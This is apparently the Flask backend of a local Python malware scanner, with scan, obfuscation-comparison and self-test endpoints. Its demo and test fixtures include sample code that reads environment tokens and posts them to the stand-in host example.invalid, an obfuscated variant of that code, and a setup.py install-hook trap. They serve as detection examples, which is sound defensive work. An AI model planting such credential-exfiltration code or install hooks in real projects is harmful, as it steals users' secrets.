"""Local Flask API and static dashboard for Code X-Ray."""
import ast, json, time
from pathlib import Path
from flask import Flask, jsonify, request, send_from_directory
from src.ast_parser import decode_bytes
from src.feature_extractor import extract
from src.scanner import MODEL_DIR, ModelMissing, _model, naive_regex_scan, obfuscate_python_code, scan_text

ROOT=Path(__file__).resolve().parent
MAX_UPLOAD=2_000_000
app=Flask(__name__,static_folder='web'); app.config['MAX_CONTENT_LENGTH']=MAX_UPLOAD

@app.after_request
def disable_browser_cache(response):
    response.headers['Cache-Control']='no-store, no-cache, must-revalidate, max-age=0'
    return response

DEMOS={
 'credential':{'title':'Password Stealer','filename':'sample.py','code':"import os, requests\nsecret = os.getenv('TOKEN')\nrequests.post('https://example.invalid/collect', data=secret)\n"},
 'obfuscated':{'title':'Hidden Encoded Malware','filename':'sample.py','code':"import os as _0xa, requests as _0xb, base64 as _0xc\n_0xd = _0xc.b64decode('c2FtcGxlIHBheWxvYWQ=')\n_0xe = _0xa.getenv('DEPLOY_TOKEN')\n_0xb.post('https://example.invalid/', data=_0xe)\n"},
 'setup_hook':{'title':'Fake Installer Trap','filename':'setup.py','code':"from setuptools import setup\nimport os\ndef install():\n    os.system('echo illustrative hook')\nsetup(name='sample', cmdclass={'install': install})\n"},
 'normal_benign':{'title':'Safe Utility Code','filename':'utility.py','code':"import json\nrecord = {'ready': True}\ntext = json.dumps(record)\n"},
 'hard_requests':{'title':'Safe Web Request','filename':'client.py','code':"import requests\ndef status(url):\n    return requests.get(url, timeout=3)\n"},
 'hard_environment':{'title':'Safe Config Reader','filename':'config.py','code':"import os\nmode = os.environ.get('APP_MODE', 'local')\n"},
}

@app.get('/')
def index(): return send_from_directory(ROOT/'web','index.html')

@app.get('/styles.css')
def stylesheet(): return send_from_directory(ROOT/'web','styles.css')

@app.get('/app.js')
def frontend(): return send_from_directory(ROOT/'web','app.js')

@app.get('/api/metrics')
def metrics():
    path=MODEL_DIR/'metrics.json'
    if not path.exists():return jsonify({'status':'MODEL_NOT_TRAINED','trained':False,'message':'Train the model with python src/train.py'}),200
    try:
        data=json.loads(path.read_text(encoding='utf-8')); _model()
        return jsonify({'status':'READY','trained':True,**data})
    except Exception as exc:return jsonify({'status':'MODEL_UNAVAILABLE','trained':False,'message':str(exc)}),200

@app.get('/api/demos')
def demos(): return jsonify(DEMOS)

@app.errorhandler(413)
def too_large(_):return jsonify({'status':'SKIPPED_TOO_LARGE','message':'Request exceeds the 2 MB upload limit'}),413

@app.post('/api/scan')
def scan():
    if request.files:
        file=request.files.get('file')
        if file is None:return jsonify({'status':'INVALID_INPUT','message':'Upload a .py file in the file field'}),400
        if not file.filename.lower().endswith('.py'):return jsonify({'status':'INVALID_INPUT','message':'Only .py uploads are supported'}),400
        raw=file.read(MAX_UPLOAD+1)
        if len(raw)>MAX_UPLOAD:return jsonify({'status':'SKIPPED_TOO_LARGE','message':'File exceeds 2 MB'}),413
        code,anomaly=decode_bytes(raw); filename=file.filename
    else:
        payload=request.get_json(silent=True)
        if not isinstance(payload,dict) or not isinstance(payload.get('code'),str):return jsonify({'status':'INVALID_INPUT','message':'Send JSON with a string code field, or upload a .py file'}),400
        code=payload['code']; filename=payload.get('filename','<browser>.py'); anomaly='\x00' in code
    try: result=scan_text(code,filename)
    except ModelMissing as exc:return jsonify({'status':'MODEL_NOT_TRAINED','message':str(exc)}),503
    if anomaly:
        result.setdefault('features',{})['has_null_bytes_or_encoding_anomaly']=1
        result['encoding_anomaly']=True
    return jsonify(result)

@app.post('/api/obfuscate-battle')
def battle():
    payload=request.get_json(silent=True)
    if not isinstance(payload,dict) or not isinstance(payload.get('code'),str):return jsonify({'status':'INVALID_INPUT','message':'Send JSON with a string code field'}),400
    original=payload['code']; obfuscated=obfuscate_python_code(original)
    if not original.strip():return jsonify({'status':'INVALID_INPUT','message':'Python code cannot be empty.'}),400
    if len(original.encode('utf-8','replace'))>MAX_UPLOAD:return jsonify({'status':'SKIPPED_TOO_LARGE','message':'Code exceeds the 2 MB limit.'}),413
    try:ast.parse(original)
    except (SyntaxError,ValueError,RecursionError) as exc:return jsonify({'status':'PARSE_ERROR','message':f'Python syntax could not be read: {exc}'}),400
    try:
        before=scan_text(original,payload.get('filename','battle.py')); after=scan_text(obfuscated,payload.get('filename','battle.py'))
        tree1=ast.parse(original); tree2=ast.parse(obfuscated)
        _,v,_=_model(); f1,ng1,_,_=extract(tree1,original); f2,ng2,_,_=extract(tree2,obfuscated)
        a=v.transform([' '.join(ng1['bigrams']+ng1['trigrams'])]); b=v.transform([' '.join(ng2['bigrams']+ng2['trigrams'])])
        denom=float((a.multiply(a).sum()**.5)*(b.multiply(b).sum()**.5)); similarity=float(a.multiply(b).sum()/denom) if denom else 1.0
    except ModelMissing as exc:return jsonify({'status':'MODEL_NOT_TRAINED','message':str(exc)}),503
    except (SyntaxError,ValueError,RecursionError):similarity=0.0
    return jsonify({'status':'OK','original':{'code':original,'result':before,'basic_keyword_scanner':naive_regex_scan(original)},'obfuscated':{'code':obfuscated,'result':after,'basic_keyword_scanner':naive_regex_scan(obfuscated)},'similarity':round(similarity*100,2)})

def _scenario(name,code,expected,filename='<scenario>.py',check=None):
    start=time.perf_counter(); result=scan_text(code,filename); elapsed=round((time.perf_counter()-start)*1000,2)
    passed=(result.get('status')==expected[0] and (expected[1] is None or result.get('level')==expected[1]))
    if check: passed=bool(check(result)) and passed
    return {'name':name,'status':'PASS' if passed else 'FAIL','latency_ms':elapsed,'risk':result.get('risk',0),'level':result.get('level','LOW'),'summary':result.get('message') or f"Expected {expected}, observed {result.get('status')}/{result.get('level')}",'details':result}

@app.post('/api/run-simulation')
def run_simulation():
    cases=[
      _scenario('Safe Code',DEMOS['normal_benign']['code'],('OK','LOW')),
      _scenario('Safe Web & Config Code',"import os, requests\nmode=os.environ.get('MODE', 'local')\nresponse=requests.get('https://example.invalid/status', timeout=3)",('OK','LOW')),
      _scenario('Password Stealer',"import os, requests\nsecret=os.getenv('TOKEN')\nrequests.post('https://example.invalid/collect',data=secret)",('OK','HIGH'),check=lambda r:bool(r.get('evidence',{}).get('closest_source_sink'))),
      _scenario('Disguised Malware',"import os as q, requests as r\nx=q.getenv('TOKEN')\nr.post('https://example.invalid/collect',data=x)",('OK','HIGH')),
      _scenario('Fake Installer Trap',DEMOS['setup_hook']['code'],('OK','HIGH'),'setup.py',check=lambda r:bool(r.get('features',{}).get('has_setup_install_hook'))),
    ]
    start=time.perf_counter(); edge={'empty':scan_text('')['status'],'syntax':scan_text('def broken(:')['status'],'null':scan_text("x='\x00'")['features'].get('has_null_bytes_or_encoding_anomaly'),'deep':scan_text('x='+'('*400+'1'+')'*400)['status']}
    ok=edge['empty']=='EMPTY_OR_NO_AST_NODES' and edge['syntax']=='PARSE_ERROR' and edge['null']==1 and edge['deep'] in ('OK','PARSE_ERROR')
    cases.append({'name':'Broken & Weird Files','status':'PASS' if ok else 'FAIL','latency_ms':round((time.perf_counter()-start)*1000,2),'risk':0,'level':'LOW','summary':'Empty, broken, and deeply nested files handled safely','details':edge})
    return jsonify({'status':'PASS' if all(x['status']=='PASS' for x in cases) else 'FAIL','passed':sum(x['status']=='PASS' for x in cases),'total':len(cases),'scenarios':cases})

if __name__=='__main__':app.run(host='127.0.0.1',port=5000,debug=False)
